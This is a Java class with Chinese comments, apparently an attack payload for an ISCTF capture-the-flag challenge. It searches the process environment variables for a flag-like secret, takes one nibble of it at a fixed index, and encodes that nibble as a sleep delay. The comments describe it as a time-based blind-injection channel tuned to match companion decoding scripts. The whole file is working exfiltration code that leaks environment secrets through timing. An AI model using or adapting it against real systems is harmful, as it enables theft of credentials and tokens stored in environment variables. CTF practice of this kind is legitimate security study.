import java.util.*;
// 读环境变量里含 ISCTF{ 的【完整值】，按 ASCII 半字节编码（偶数=低4位, 奇数=高4位）
public class ScanEnv {
    // 时间盲注档距参数（必须与 flagread.py / dec.py 保持一致）
    static final long BASE_MS = 3000L;       // 基础延时
    static final long STEP_MS = 600L;        // 每档间距：原 300ms，加大以抗抖动
    static final long SENTINEL_MS = 15000L;  // 哨兵：必须 > BASE_MS + 15*STEP_MS = 12000
    static final int IDX = 60;
    public static void open() {
        String val = null;
        for (String v : System.getenv().values()) {
            if (v == null) continue;
            // 判断：定位 flag 起点 + 确认有闭合的 }，只截取干净的 flag{...}
            int i = v.indexOf("ISCTF{");
            if (i < 0) i = v.toLowerCase().indexOf("flag{");
            if (i < 0) continue;
            int e = v.indexOf('}', i);
            if (e < 0) continue;                  // 没有 } = 不是完整 flag，跳过
            val = v.substring(i, e + 1);          // 丢掉 flag 前后的其他内容，避免读错位
            break;
        }
        try {
            int nib = -1;
            if (val != null && IDX / 2 < val.length()) {
                int ch = val.charAt(IDX / 2);
                nib = (IDX % 2 == 0) ? (ch & 15) : ((ch >> 4) & 15);
            }
            if (nib < 0) { Thread.sleep(SENTINEL_MS); return; }   // 读完整串后哨兵
            Thread.sleep(BASE_MS + STEP_MS * nib);
        } catch (Throwable t) {}
    }
}
